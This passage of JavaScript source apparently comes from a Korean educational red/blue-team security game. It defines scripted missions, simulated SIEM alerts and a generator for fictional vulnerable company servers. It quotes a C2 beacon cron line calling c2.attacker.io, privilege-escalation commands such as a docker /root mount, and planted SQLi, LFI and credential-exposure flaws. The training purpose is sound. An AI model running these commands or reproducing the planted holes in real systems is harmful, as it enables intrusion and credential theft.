      ],
      2: [
        { d: 'mysql.user의 계정 해시가 덤프됐어요. 해시는 이미 빠져나가 오프라인 크랙이 가능해요.' },
        { d: 'IP 차단으론 늦어요. 모든 DB 계정 비번을 회전하고 외부(%) host를 제거하세요.' },
      ],
      3: [
        { d: "mysqld가 load_file로 /etc/passwd를 읽고, 다음은 /root/flag.txt예요. root로 실행 중이라 서버 파일을 다 읽어요." },
        { d: 'FILE 권한을 회수하고 secure_file_priv를 지정, mysqld를 비root 계정으로 격하하세요.' },
      ],
    },
    codex: 'detect', drop: 'siem', chain: ['recon', 'dbdump', 'filepriv'],
    teach: 'DB 공격도 단계가 있어요: 외부 노출·대입엔 격리·계정 잠금, 데이터 유출엔 세션 차단, 해시 덤프엔 비번 회전, FILE 권한 남용엔 권한 회수·비root 격하. 특히 DB를 외부에 두지 않고(VLAN·방화벽), root에 FILE 권한을 주지 않는 것이 근본 방어예요.',
  },
  {
    id: 'b4', side: 'blue', lvl: 2, lvlName: '중급', title: '트로이 목마 관제',
    brief: '트로이 목마가 개발 서버에 침투했어요. 피싱 메일 → SUID 백도어 설치 → C2 비콘까지, 각 단계의 신호를 읽고 올바른 방어를 고르세요.',
    rise: 2.0,
    stages: [
      { name: '피싱·위장', tech: 'phishing', sig: [{ src: 'wazuh', k: 'attack', t: 'rule 100301 · dev가 외부 도메인(security-patch.io)에서 파일 다운로드: wget http://security-patch.io/update.sh' }, { src: 'suricata', k: 'normal', t: 'HTTP 200 /wiki/notice — 내부 위키 열람' }],
        q: '외부 도메인에서 스크립트를 받았어요. 무엇을?', correct: 'quarantine', acts: [{ v: 'quarantine', t: '파일 격리 + 발신 도메인 차단', ok: true }, { v: 'watch', t: '계속 관찰', ok: false, why: '이미 악성 파일이 내려왔어요. 관찰만으론 실행을 못 막아요.' }, { v: 'lock', t: 'dev 계정 즉시 잠금', ok: false, why: '아직 실행 전 — 파일만 격리하면 돼요. 계정 잠금은 업무 차단(오탐).' }],
        pass: '의심 파일을 격리하고 도메인을 차단했어요.' },
      { name: 'SUID 백도어', tech: 'masquerade', sig: [{ src: 'wazuh', k: 'attack', t: 'rule 100302 · chmod 4755 /opt/tools/.cache/.sysmond — SUID 비트 설정 감지' }, { src: 'suricata', k: 'normal', t: 'DNS query tools.devops-team.local (내부)' }],
        q: 'SUID 바이너리가 새로 생겼어요. 무엇을?', correct: 'remove_suid', acts: [{ v: 'remove_suid', t: 'SUID 비트 제거 + 백도어 삭제 + 전체 스캔', ok: true }, { v: 'watch', t: '계속 관찰', ok: false, why: '백도어가 활성 상태예요. root 쉘을 내줄 수 있어요.' }, { v: 'block_ip', t: '출발지 IP 차단', ok: false, why: '백도어는 로컬이에요. IP 차단으론 못 막아요.' }],
        pass: 'SUID 백도어를 제거하고 시스템을 스캔했어요.' },
      { name: 'C2 비콘', tech: 'c2', sig: [{ src: 'suricata', k: 'attack', t: 'ET MALWARE C2 Beacon — 주기적 HTTP POST c2.attacker.io:443 (5분 간격)' }, { src: 'wazuh', k: 'attack', t: 'rule 100303 · 의심 cron 등록: */5 * * * * curl http://c2.attacker.io/beacon' }],
        q: 'C2 서버로 주기적 비콘이 나가고 있어요. 무엇을?', correct: 'block_c2', acts: [{ v: 'block_c2', t: 'C2 도메인 차단 + 악성 cron 삭제 + 전체 감사', ok: true }, { v: 'watch', t: '계속 관찰', ok: false, why: 'C2 채널이 살아 있으면 공격자가 추가 명령을 내려요.' }, { v: 'reboot', t: '서버 재부팅', ok: false, why: '재부팅해도 cron이 다시 비콘을 보내요. 근본 원인을 제거해야 해요.' }],
        pass: 'C2 채널을 차단하고 악성 cron을 삭제했어요. 전체 감사로 잔여 위협을 확인했어요.' },
    ],
    hints: {
      0: [
        { d: '외부 도메인에서 스크립트가 내려왔어요. 발신지가 정상인지 확인하세요 — security-patch.io 는 내부 도메인이 아니에요.' },
        { d: '파일을 먼저 격리하고 도메인을 차단하세요. 계정 잠금이나 단순 관찰은 이미 내려온 파일을 못 막아요.' },
      ],
      1: [
        { d: 'chmod 4755로 SUID 비트가 설정됐어요. 이건 누구든 root 권한으로 실행할 수 있다는 뜻이에요.' },
        { d: 'SUID 비트를 제거하고 해당 파일을 삭제하세요. IP 차단은 로컬 백도어에 무의미해요.' },
      ],
      2: [
        { d: 'C2 비콘은 공격자에게 "아직 살아있다"는 신호예요. cron이 주기적으로 보내고 있어요.' },
        { d: 'C2 도메인을 방화벽에서 차단하고, 악성 cron 항목을 삭제하세요. 서버 재부팅으론 cron이 다시 돌아요.' },
      ],
    },
    codex: 'trojan', drop: 'shield', chain: ['phishing', 'userexec', 'masquerade', 'c2'],
    teach: '트로이 목마 공격은 단계별로 대응해야 해요: 피싱 파일 유입엔 격리+도메인 차단, SUID 백도어엔 비트 제거+삭제+스캔, C2 비콘엔 도메인 차단+cron 삭제+전체 감사. 사전 방어: 발신 도메인 검증, 보안 인식 교육, SUID 정기 감사, 이상 외부 통신 모니터링.',
  },
];
const ALL_MISSIONS = {}; [...RED, ...BLUE].forEach(m => ALL_MISSIONS[m.id] = m);
function unlocked(m) { // 난이도 ramp: lvl1은 항상, lvl2는 같은 진영 lvl1 클리어 시
  if (m.lvl <= 1) return true;
  const prev = (m.side === 'red' ? RED : BLUE).find(x => x.lvl === m.lvl - 1);
  return !prev || G.cleared[prev.id];
}

/* ───────── 무한 작전: 사건 생성기 ─────────
   정답 경로(자격증명 은닉처 → 계정 전환 → 권한 허점)를 먼저 고르고 그 주변에 회사 테마의 파일을 뿌린다.
   같은 사건 번호 = 같은 서버. 창은 그 경로로 침투하고, 방패는 그 경로에서 나오는 관제 신호를 읽고 막는다.
   은닉처 4종 × 권한 허점 3종 = 12가지, 겉모습은 회사 테마로 매번 다르다. 전부 스크립트된 교육용 시뮬레이션. */
function seedRng(str) { // 문자열 → 결정적 난수
  let h = 1779033703 ^ str.length; for (let i = 0; i < str.length; i++) { h = Math.imul(h ^ str.charCodeAt(i), 3432918353); h = h << 13 | h >>> 19; }
  let a = (h ^= h >>> 16) >>> 0;
  return () => { a |= 0; a = a + 0x6D2B79F5 | 0; let t = Math.imul(a ^ a >>> 15, 1 | a); t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; };
}
// 회사 테마 — 이름·사람·말투·잡동사니 파일/정상 신호만 다르다(풀이 구조는 같음)
const THEMES = [
  { key: 'shop', ic: '🛒', orgs: ['모아마켓', '달빛상점', '오늘장터'], dir: 'shop', svc: '주문 서버', pivotHost: 'int-db', words: ['Sale', 'Cart', 'Coupon', 'Parcel', 'Deal'],
    foot: [{ u: 'cs', who: '고객센터 한지우 사원' }, { u: 'md', who: '상품기획 오세린 MD' }, { u: 'store', who: '운영팀 김도윤 대리' }],
    targets: [{ u: 'backup', who: '백업 담당 박과장' }, { u: 'deploy', who: '배포 담당 이선임' }, { u: 'batch', who: '정산 담당 최주임' }],
    todo: ['주말 특가 배너 교체', '반품 문의 12건 답장', '택배사 송장 오류 확인'],
    filler: { 'returns.txt': '반품 접수\n#4412 운동화 사이즈 교환\n#4413 머그컵 파손 — 사진 요청함', 'banner.md': '# 배너 시안\n- 블랙프라이데이: 빨강 말고 남색으로\n- 문구 "오늘만 이 가격" 과장 아닌지 법무 확인' },
    web: '<h1>오늘의 특가</h1>', log: 'order-api[812]: 주문 #88213 결제 완료\ncoupon[733]: WELCOME10 사용',
    noise: ['order-api[812]: 주문 #88213 결제 완료 (200)', 'HTTP 200 /static/app.css', 'coupon[733]: 쿠폰 WELCOME10 정상 사용', 'cron[705]: 야간 정산 배치 시작(승인됨)'] },
  { key: 'hosp', ic: '🏥', orgs: ['새봄병원', '한빛의원', '푸른숲병원'], dir: 'his', svc: '원무 서버', pivotHost: 'int-his', words: ['Ward', 'Chart', 'Nurse', 'Clinic', 'Round'],
    foot: [{ u: 'desk', who: '원무과 정하늘 사원' }, { u: 'nurse', who: '7병동 윤서아 간호사' }, { u: 'recept', who: '접수창구 강민재 주임' }],
    targets: [{ u: 'backup', who: '전산실 백업 담당 홍계장' }, { u: 'report', who: '통계 담당 문선생' }, { u: 'deploy', who: '외주 유지보수 송기사' }],
    todo: ['야간 접수 마감 확인', '진료비 영수증 재발행 3건', '프린터 토너 신청'],
    filler: { 'shift.txt': '이번 주 당직\n월 정하늘 / 화 윤서아 / 수 강민재\n※ 야간엔 전산실 내선 4401', 'notice.md': '# 공지\n- 금요일 02시 서버 점검\n- 점검 중 접수는 수기 대장으로' },
    web: '<h1>진료 예약</h1>', log: 'his-web[640]: 예약 화면 응답 200\nprinter[221]: 영수증 출력 완료',
    noise: ['his-web[640]: 예약 화면 응답 200', 'printer[221]: 영수증 출력 완료', 'HTTP 200 /health', 'cron[702]: 야간 통계 집계(승인됨)'] },
  { key: 'game', ic: '🎮', orgs: ['픽셀고래', '달토끼게임즈', '붉은여우스튜디오'], dir: 'game', svc: '빌드 서버', pivotHost: 'int-build', words: ['Patch', 'Boss', 'Quest', 'Loot', 'Raid'],
    foot: [{ u: 'qa', who: 'QA 서지호 테스터' }, { u: 'art', who: '아트팀 민가온 디자이너' }, { u: 'client', who: '클라이언트 개발 조하람' }],
    targets: [{ u: 'build', who: '빌드 담당 남팀장' }, { u: 'deploy', who: '라이브 배포 담당 유선임' }, { u: 'backup', who: '인프라 백업 담당 차과장' }],
    todo: ['보스방 충돌 버그 재현', '패치노트 초안', '점심 회식 인원 취합'],
    filler: { 'bugs.txt': '재현된 버그\n- 3스테이지 벽 뚫림 (10번 중 2번)\n- 상점 가격 0원 표시 → 급함!', 'patchnote.md': '# 1.4.2\n- 보스 체력 10% 하향\n- 고양이 펫 추가' },
    web: '<h1>패치 다운로드</h1>', log: 'build[1190]: 1.4.2-rc3 빌드 성공\nupload[1201]: 패치 파일 업로드 완료',
    noise: ['build[1190]: 1.4.2-rc3 빌드 성공', 'upload[1201]: 패치 파일 업로드 완료', 'HTTP 200 /launcher/version', 'cron[709]: 야간 에셋 백업(승인됨)'] },
  { key: 'lab', ic: '🔬', orgs: ['한울대 연구실', '바다생명 연구소', '별빛천문 연구실'], dir: 'lab', svc: '실험 데이터 서버', pivotHost: 'int-data', words: ['Sample', 'Thesis', 'Probe', 'Lab', 'Data'],
    foot: [{ u: 'intern', who: '학부 인턴 배수아' }, { u: 'grad', who: '석사과정 임도현' }, { u: 'ta', who: '조교 권나래' }],
    targets: [{ u: 'backup', who: '서버 관리 황선배' }, { u: 'batch', who: '분석 작업 담당 노박사' }, { u: 'deploy', who: '랩 홈페이지 담당 표선배' }],
    todo: ['시료 37번 재측정', '랩미팅 발표자료', '냉장고 청소 당번'],
    filler: { 'meeting.txt': '랩미팅 메모\n- 교수님: 그래프 축 단위 꼭 적을 것\n- 다음 주 발표: 임도현', 'samples.md': '# 시료 목록\n- 35 정상\n- 36 오염 의심\n- 37 재측정' },
    web: '<h1>연구실 소개</h1>', log: 'jupyter[3310]: 노트북 저장됨\ncron[3402]: 야간 분석 작업 시작',
    noise: ['jupyter[3310]: 노트북 저장됨', 'cron[3402]: 야간 분석 작업(승인됨)', 'HTTP 200 /lab/index.html', 'backup[3501]: 데이터셋 스냅샷 완료'] },
];
const SPOTS = { memo: '홈 폴더 메모', conf: '설정 파일', hist: '명령 기록', script: '백업 스크립트', sniff: '네트워크 캡처', memdump: '프로세스 메모리', keyfile: 'SSH 키 탈취', token: '토큰·세션 탈취' };
const SPOTS_BY_DIFF = {
  easy:   ['memo', 'conf', 'hist', 'script'],
  normal: ['memo', 'conf', 'hist', 'script', 'sniff', 'keyfile'],
  hard:   ['memo', 'conf', 'hist', 'script', 'sniff', 'keyfile', 'memdump', 'token'],
};
const FLAWS = {
  all:    { nm: '(ALL) sudo',        codex: 'sudo',   win: 'sudo cat /root/flag.txt',                           sudo: ['ALL'],       rootRead: false },
  cat:    { nm: 'root로 쓰는 cat',    codex: 'sudo',   win: 'sudo cat /root/flag.txt',                           sudo: ['/bin/cat'],  rootRead: false },
  perm:   { nm: '느슨한 파일 권한',   codex: 'perm',   win: 'cat /root/flag.txt',                                sudo: [],            rootRead: true },
  suid:   { nm: 'SUID 바이너리',     codex: 'suid',   win: '/usr/local/bin/viewer /root/flag.txt',               sudo: [],            rootRead: false },
  cron:   { nm: 'Cron job 악용',     codex: 'cron',   win: 'cat /tmp/flag.txt',                                 sudo: [],            rootRead: false },
  cronrw: { nm: 'Cron 지속성',      codex: 'cronpersist', win: 'cat /etc/shadow',                               sudo: [],            rootRead: false },
  docker: { nm: 'Docker 탈출',       codex: 'docker', win: 'docker run -v /root:/mnt alpine cat /mnt/flag.txt', sudo: [],            rootRead: false },
  solaris: { nm: 'Solaris CDE 익스플로잇', codex: 'solarisexploit', win: 'cat /root/flag.txt', sudo: [], rootRead: false },
  mysql_udf: { nm: 'MySQL UDF 권한 상승', codex: 'udf', win: 'cat /root/flag.txt', sudo: [], rootRead: false },
  cap_abuse: { nm: 'Capability 악용', codex: 'capabuse', win: 'cat /root/flag.txt', sudo: [], rootRead: false },
  path_hijack: { nm: 'PATH 하이재킹', codex: 'pathhijack', win: 'cat /tmp/flag.txt', sudo: [], rootRead: false },
  passwd_write: { nm: '/etc/passwd 쓰기', codex: 'passwdwrite', win: 'cat /root/flag.txt', sudo: [], rootRead: false },
  kernel: { nm: '커널 익스플로잇', codex: 'kernelexploit', win: 'cat /root/flag.txt', sudo: [], rootRead: false },
};
// 사건의 핵심 선택 — 같은 seed면 양 진영이 똑같은 서버를 공유한다

// 외부 단계(정찰 → 발견 → 초기 침투) 데이터 생성 — 공격 경로 12종, 난이도별 분기
const EXT_PATHS = ['web_recon', 'brute_force', 'web_vuln', 'dir_enum', 'snmp_enum', 'x11_spy', 'nfs_mount', 'ftp_upload', 'sqli_login', 'sqli_union', 'nosql_noauth', 'db_pentest', 'ldap_enum', 'web_login_enum', 'cookie_hijack', 'ssrf_pivot', 'lfi_rce', 'jwt_forge', 'dns_zone', 'blind_sqli', 'webapp_scan'];
const EXT_PATHS_BY_DIFF = {
  easy:   ['web_recon', 'brute_force', 'web_login_enum'],
  normal: ['web_vuln', 'dir_enum', 'nfs_mount', 'ftp_upload', 'sqli_login', 'nosql_noauth', 'ldap_enum', 'cookie_hijack', 'webapp_scan'],
  hard:   ['snmp_enum', 'x11_spy', 'sqli_union', 'db_pentest', 'ssrf_pivot', 'lfi_rce', 'jwt_forge', 'dns_zone', 'blind_sqli'],
};
function genExtPhase(c) {
  const { th, org, foot, tgt, pick, seed, pw: _ } = c, rng = seedRng('ext:' + seed);
  const ip = '10.66.' + (1 + Math.floor(rng() * 254)) + '.' + (1 + Math.floor(rng() * 254));
  const diffKey = (typeof G !== 'undefined' && G.diff) || 'normal';
  const pool = EXT_PATHS_BY_DIFF[diffKey] || EXT_PATHS;
  const attackPath = pool[Math.floor(rng() * pool.length)];
  const sshUser = foot.u, w1 = th.words[Math.floor(rng() * th.words.length)];
  const sshPw = w1.toLowerCase() + (100 + Math.floor(rng() * 900));
  const staffHtml = `<h1>${org}</h1><p>${th.svc} 관리 포털</p><p>인가된 직원만 접근할 수 있습니다.</p>`;
  const webPages = {};
  const mainReveals = false;
  webPages['http://ubuntu-arena/'] = webPages['http://ubuntu-arena'] = webPages['http://' + ip + '/'] = webPages['http://' + ip] = { body: staffHtml, reveals: mainReveals };
  // ── 기업 웹사이트 정찰 레이어 (www.ubuntu-arena.com) — 브라우저로 둘러보고 소스에서 진입점 단서 발견 ──
  const corp = org + '(주)', corpMail = 'ubuntu-arena.com', staffName = foot.who;
  // 시나리오의 실제 취약점(attackPath)을 가리키는 소스 코드 주석(진입점 단서)
  const PLANT = {
    web_recon:   '<!-- NOTE: 직원 계정이 /wp-json REST API로 공개 조회됨 — 비공개 처리 필요 -->',
    brute_force: '<!-- NOTE: SSH 비밀번호 정책 약함(단어+3자리 숫자) — 강화 요망 -->',
    web_vuln:    '<!-- TODO: 배포 스크립트가 .env 를 웹 루트에 남김 — DB/SSH 자격증명 노출! 제거할 것 -->',
    dir_enum:    '<!-- TODO: /backup/ 디렉터리에 credentials.txt 남아있음 — 정리 요망 -->',
    sqli_login:  "<!-- TODO: /login 쿼리가 문자열 결합 방식 — prepared statement로 교체 (SQLi 위험) -->",
    sqli_union:  '<!-- TODO: /search?q= 파라미터 미검증 — UNION SQLi 가능, 파라미터화 필요 -->',
    blind_sqli:  '<!-- TODO: gallery.php?id= 파라미터 prepared statement로 교체 (Blind SQLi 위험) -->',
    webapp_scan: '<!-- NOTE: 보안 점검 전 — 입력값 검증/보안 헤더(CSP,HSTS) 미적용 상태 -->',
    nosql_noauth:'<!-- NOTE: MongoDB(27017) 인증 미설정 + 외부 노출 — 조치 요망 -->',
    db_pentest:  '<!-- NOTE: MySQL(3306) 외부 바인딩 + root 약한 비번 — 내부망 제한 필요 -->',
    ldap_enum:   '<!-- NOTE: LDAP(389) 익명 바인딩 허용 중 — 비활성화 요망 -->',
    web_login_enum:'<!-- FIXME: 로그인 에러 메시지가 계정 존재 여부를 노출함 — 메시지 통일 -->',
    cookie_hijack:'<!-- FIXME: 세션 쿠키에 role 값 평문 저장 — 서버측 재검증 필요 -->',
    ssrf_pivot:  '<!-- TODO: /preview?url= 가 내부망까지 요청 전달(SSRF) — 화이트리스트 필요 -->',
    lfi_rce:     '<!-- TODO: /view?page= 경로순회 필터 없음(LFI) — basename() 처리 필요 -->',
    jwt_forge:   '<!-- TODO: JWT 서명 비밀키가 기본값/약함 — 강력한 키로 교체 요망 -->',
    dns_zone:    '<!-- NOTE: 내부 DNS zone transfer(AXFR) 전체 허용 중 — 특정 IP로 제한 필요 -->',
    snmp_enum:   "<!-- NOTE: SNMP community 'public' 사용 중 — 변경 요망 -->",
    x11_spy:     '<!-- NOTE: X11 디스플레이에 xhost + 설정됨 — 접근제어 필요 -->',
    nfs_mount:   '<!-- NOTE: NFS /srv/shared no_root_squash 공유 — 조치 요망 -->',
    ftp_upload:  '<!-- NOTE: FTP 익명 업로드 허용 상태 — 비활성화 요망 -->',
  };
  // 미지 스택(오픈엔디드): 난이도로 진입점 단서(telegraphing)를 조절한다.
  //  쉬움=정확한 취약점을 소스 주석으로 명시 · 보통=영역만 암시 · 어려움=무해한 일반 주석(열거로 직접 발견)
  const PLANT_AREA = { // 보통용: 취약점 이름 대신 '영역'만 암시
    sqli_login: '입력(로그인) 처리', sqli_union: '입력(검색) 처리', blind_sqli: '입력(파라미터) 처리', lfi_rce: '입력(파라미터) 처리',
    ssrf_pivot: '서버측 외부요청 기능', jwt_forge: 'API 인증/토큰', cookie_hijack: '세션/인증', web_login_enum: '로그인 응답',
    web_vuln: '웹 루트 파일 노출', dir_enum: '웹 루트 파일 노출', webapp_scan: '웹 애플리케이션 전반',
    web_recon: '계정/디렉터리 노출', brute_force: '인증 정책', snmp_enum: '관리 서비스 노출', ldap_enum: '디렉터리 서비스',
    nfs_mount: '파일 공유 서비스', ftp_upload: '파일 전송 서비스', nosql_noauth: '데이터베이스 노출', db_pentest: '데이터베이스 노출',
    dns_zone: 'DNS 구성', x11_spy: '원격 디스플레이',
  };
  const plantEasy = PLANT[attackPath] || '<!-- NOTE: 분기 정기 보안 점검 일정 수립 필요 -->';
  const plant = diffKey === 'easy' ? plantEasy
    : diffKey === 'normal' ? `<!-- TODO: ${PLANT_AREA[attackPath] || '일부 기능'} 보안 재점검 필요 (상세는 점검 보고서 참조) -->`
    : '<!-- NOTE: 분기 정보보안 점검 진행 예정 — 담당: 정보보안팀 -->'; // 어려움: 취약점 단서 없음
  const ROBO = { web_vuln: '/.env', dir_enum: '/backup/', sqli_login: '/admin_portal/', sqli_union: '/search', blind_sqli: '/gallery.php', cookie_hijack: '/admin', ssrf_pivot: '/preview', lfi_rce: '/view', jwt_forge: '/api/', dns_zone: '/internal/', db_pentest: '/db-admin/', nosql_noauth: '/db-admin/', ldap_enum: '/ldap/', web_login_enum: '/login', web_recon: '/wp-json/', brute_force: '/.ssh/' };
  // 어려움: robots.txt가 정확한 취약 경로를 흘리지 않음(일반 항목만). 쉬움·보통은 단서로 노출.
  const roboHit = diffKey === 'hard' ? null : (ROBO[attackPath] || '/admin_portal/');
  const brNav = `<nav><a href="/index.php">홈</a> | <a href="/about.php">회사소개</a> | <a href="/products.php">서비스</a> | <a href="/login.php">직원 로그인</a> | <a href="/contact.php">문의</a></nav>`;
  const corpIndex = `<!doctype html>\n<html lang="ko">\n<head>\n<meta charset="utf-8">\n<title>${corp} — ${th.svc}</title>\n<meta name="generator" content="CorpCMS 3.2">\n${plant}\n<script src="/js/app.js"></script>\n</head>\n<body>\n<header><h1>${corp}</h1><p>${th.svc} 분야를 선도하는 기업</p></header>\n${brNav}\n<main>\n<h2>환영합니다</h2>\n<p>${corp}는 신뢰받는 ${th.svc} 서비스를 제공합니다. 직원 전용 포털은 상단 메뉴에서 로그인하세요.</p>\n<!-- 사내 포털은 인가된 직원만 접근 가능합니다 -->\n</main>\n<footer><small>© 2026 ${corp} · ${corpMail} · 문의: webmaster@${corpMail}</small></footer>\n</body>\n</html>`;
  webPages['http://ubuntu-arena/'] = webPages['http://ubuntu-arena'] = webPages['http://' + ip + '/'] = webPages['http://' + ip] = webPages['http://ubuntu-arena/index.php'] = { body: corpIndex, reveals: false };
  const corpAbout = `<!doctype html>\n<html lang="ko"><head><meta charset="utf-8"><title>회사소개 — ${corp}</title></head>\n<body>\n<header><h1>회사소개</h1></header>\n${brNav}\n<main>\n<h2>${corp}</h2>\n<p>설립 2019년. ${th.svc} 전문.</p>\n<h3>담당자</h3>\n<ul>\n<li>${staffName} · 시스템 관리자 · <a href="mailto:${sshUser}@${corpMail}">${sshUser}@${corpMail}</a></li>\n<li>보안팀 · <a href="mailto:security@${corpMail}">security@${corpMail}</a></li>\n</ul>\n<!-- 관리자 계정 ID: ${sshUser} (이메일 앞부분) -->\n</main>\n</body></html>`;
  webPages['http://ubuntu-arena/about.php'] = { body: corpAbout, reveals: false };
  const corpLogin = `<!doctype html>\n<html lang="ko"><head><meta charset="utf-8"><title>직원 로그인 — ${corp}</title></head>\n<body>\n<header><h1>직원 로그인</h1></header>\n${brNav}\n<main>\n<form action="/login" method="POST">\n<input type="text" name="user" placeholder="사번 또는 아이디">\n<input type="password" name="pass" placeholder="비밀번호">\n<input type="hidden" name="role" value="user">\n<!-- role 필드는 클라이언트에서 전송됨 — 서버가 재검증하는지 확인 필요 -->\n<button type="submit">로그인</button>\n</form>\n</main>\n</body></html>`;
  webPages['http://ubuntu-arena/login.php'] = { body: corpLogin, reveals: false };
  webPages['http://ubuntu-arena/products.php'] = { body: `<!doctype html>\n<html lang="ko"><head><meta charset="utf-8"><title>서비스 — ${corp}</title></head>\n<body><header><h1>서비스 안내</h1></header>${brNav}<main><h2>${th.svc}</h2><p>맞춤형 ${th.svc} 솔루션을 제공합니다.</p><ul><li>컨설팅</li><li>구축</li><li>운영</li></ul></main></body></html>`, reveals: false };
  webPages['http://ubuntu-arena/contact.php'] = { body: `<!doctype html>\n<html lang="ko"><head><meta charset="utf-8"><title>문의 — ${corp}</title></head>\n<body><header><h1>문의하기</h1></header>${brNav}<main><p>담당자: ${staffName}</p><p>이메일: <a href="mailto:${sshUser}@${corpMail}">${sshUser}@${corpMail}</a></p><p>주소: 서울시 (본사)</p></main></body></html>`, reveals: false };
  webPages['http://ubuntu-arena/robots.txt'] = { body: `# robots.txt for ${corpMail}\nUser-agent: *\nDisallow: /admin_portal/\nDisallow: /backup/\nDisallow: /.git/\n${roboHit ? 'Disallow: ' + roboHit + '\n' : ''}Sitemap: http://${corpMail}/sitemap.xml`, reveals: false };
  webPages['http://ubuntu-arena/sitemap.xml'] = { body: `<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n  <url><loc>http://${corpMail}/index.php</loc></url>\n  <url><loc>http://${corpMail}/about.php</loc></url>\n  <url><loc>http://${corpMail}/products.php</loc></url>\n  <url><loc>http://${corpMail}/login.php</loc></url>\n  <url><loc>http://${corpMail}/contact.php</loc></url>\n</urlset>`, reveals: false };
  const appJs = (attackPath === 'jwt_forge' || attackPath === 'ssrf_pivot')
    ? `// ${corp} front-end app.js\nconst API_BASE = '/api/v1';\nfetch(API_BASE + '/users');      // 공개 사용자 목록\nfetch(API_BASE + '/admin');      // TODO: 인증 토큰 검증 추가 필요\n// 내부 미리보기: /preview?url=\n`
    : `// ${corp} front-end app.js\n(function(){ window.__track = function(ev){ /* analytics stub */ }; })();\n`;
  webPages['http://ubuntu-arena/js/app.js'] = { body: appJs, reveals: false };
  // ── 사용자 열거: SMTP VRFY / WordPress REST API / finger ──
  let smtpUsers = null;
  if (attackPath === 'web_recon') {
    const wpUsersJson = JSON.stringify([
      { id: 1, name: 'admin', slug: 'admin', description: '', link: 'http://ubuntu-arena/?author=1' },
      { id: 2, name: foot.who, slug: sshUser, description: th.svc + ' 담당자', link: 'http://ubuntu-arena/?author=2' }
    ], null, 2);
    webPages['http://ubuntu-arena/wp-json/wp/v2/users'] = webPages['http://' + ip + '/wp-json/wp/v2/users'] = { body: wpUsersJson, reveals: true };
    smtpUsers = [sshUser, 'root', 'www-data', 'admin'];
  }
  // 경로별 추가 웹 자원
  let niktoFinds = null, gobusterFinds = null;
  if (attackPath === 'web_vuln') {
    const envBody = '# ' + org + ' config\nDB_HOST=' + ip + '\nSSH_USER=' + sshUser + '\nSSH_PASS=' + sshPw + '\n# TODO: vault로 옮기기';
    webPages['http://ubuntu-arena/.env'] = webPages['http://' + ip + '/.env'] = { body: envBody, reveals: true };
    niktoFinds = ['+ OSVDB-3092: /.env: 환경 설정 파일이 외부에 노출되어 있습니다', '+ OSVDB-3268: /icons/: 디렉터리 인덱싱이 활성화되어 있습니다', '+ /: HTTP TRACE 메서드가 활성화되어 있습니다'];
  } else if (attackPath === 'dir_enum') {
    const credBody = org + ' 서버 접속 정보(임시)\n' + sshUser + ' / ' + sshPw + '\n※ 보안팀 확인 후 삭제할 것';
    webPages['http://ubuntu-arena/backup/credentials.txt'] = webPages['http://' + ip + '/backup/credentials.txt'] = { body: credBody, reveals: true };
    gobusterFinds = ['/index.html          (Status: 200) [Size: ' + (120 + Math.floor(rng() * 300)) + ']',
      '/backup              (Status: 301) [Size: 178] [--> /backup/]',
      '/icons               (Status: 403) [Size: 277]',
      '/server-status       (Status: 403) [Size: 277]'];
  }
  // ── 신규 경로: SNMP 열거, X11 첩보, NFS 마운트 ──
  let snmpCommunity = null, nfsExport = null, nfsCredFile = null;
  if (attackPath === 'snmp_enum') {
    snmpCommunity = rng() > .5 ? 'public' : (['monitor', 'admin123', 'snmp_ro'])[Math.floor(rng() * 3)];
  } else if (attackPath === 'x11_spy') {
    // x11_spy: 타겟이 주기적으로 비밀번호를 입력하는 시나리오
  } else if (attackPath === 'nfs_mount') {
    nfsExport = '/srv/shared';
    nfsCredFile = '.ssh_creds.bak';
  }
  // ── 신규 경로: SQL Injection, NoSQL 무인증 ──
  let sqliData = null, nosqlData = null;
  if (attackPath === 'sqli_login') {
    const loginForm = `<html><body><h1>${org} 관리 포털</h1><form action="/login" method="POST"><input name="user" placeholder="사용자"><input name="pass" type="password" placeholder="비밀번호"><button>로그인</button></form></body></html>`;
    webPages['http://ubuntu-arena/login'] = webPages['http://' + ip + '/login'] = { body: loginForm, reveals: false };
    sqliData = { dbName: org.replace(/\s/g, '_').toLowerCase() + '_db', table: 'users', cols: ['id', 'username', 'password', 'email'], users: [{ id: 1, username: 'admin', password: 'admin@' + org.split(' ')[0] + '!2024', email: 'admin@' + org.toLowerCase().replace(/\s/g, '') + '.co.kr' }, { id: 2, username: sshUser, password: sshPw, email: sshUser + '@' + org.toLowerCase().replace(/\s/g, '') + '.co.kr' }] };
  } else if (attackPath === 'sqli_union') {
    const searchPage = `<html><body><h1>${org} 직원 검색</h1><form action="/search" method="GET"><input name="q" placeholder="이름 검색"><button>검색</button></form><p>직원 이름을 입력하면 정보를 조회합니다.</p></body></html>`;
    webPages['http://ubuntu-arena/search'] = webPages['http://' + ip + '/search'] = { body: searchPage, reveals: false };
    sqliData = { dbName: org.replace(/\s/g, '_').toLowerCase() + '_db', table: 'users', cols: ['id', 'username', 'password', 'email'], users: [{ id: 1, username: 'admin', password: 'admin@' + org.split(' ')[0] + '!2024', email: 'admin@' + org.toLowerCase().replace(/\s/g, '') + '.co.kr' }, { id: 2, username: sshUser, password: sshPw, email: sshUser + '@' + org.toLowerCase().replace(/\s/g, '') + '.co.kr' }] };
  } else if (attackPath === 'nosql_noauth') {
    nosqlData = { dbName: 'admin', collections: ['users', 'sessions', 'config'], users: [{ _id: 'ObjectId("6571a1b2c3d4e5f6a7b8c9d0")', username: 'admin', password: 'admin_' + org.split(' ')[0].toLowerCase() + '!', role: 'admin' }, { _id: 'ObjectId("6571a1b2c3d4e5f6a7b8c9d1")', username: sshUser, password: sshPw, role: 'user' }] };
  }
  // ── 신규 경로: Blind SQL Injection ──
  let blindSqliData = null;
  if (attackPath === 'blind_sqli') {
    const galleryPage = `<!doctype html>\n<html lang="ko"><head><meta charset="utf-8"><title>사내 갤러리 — ${org}</title></head>\n<body>\n<header><h1>${org} 사내 갤러리</h1></header>\n<main>\n<p>등록된 이미지를 id로 조회합니다.</p>\n<ul>\n<li><a href="/gallery.php?id=1">1번 이미지 (derpy.png)</a></li>\n<li><a href="/gallery.php?id=2">2번 이미지 (cat.png)</a></li>\n<li><a href="/gallery.php?id=3">3번 이미지 (flag.png)</a></li>\n</ul>\n<!-- gallery.php?id= 는 내부 MySQL(${'user'}s 테이블 보유)에서 바로 조회함 — prepared statement 미적용 -->\n</main>\n</body></html>`;
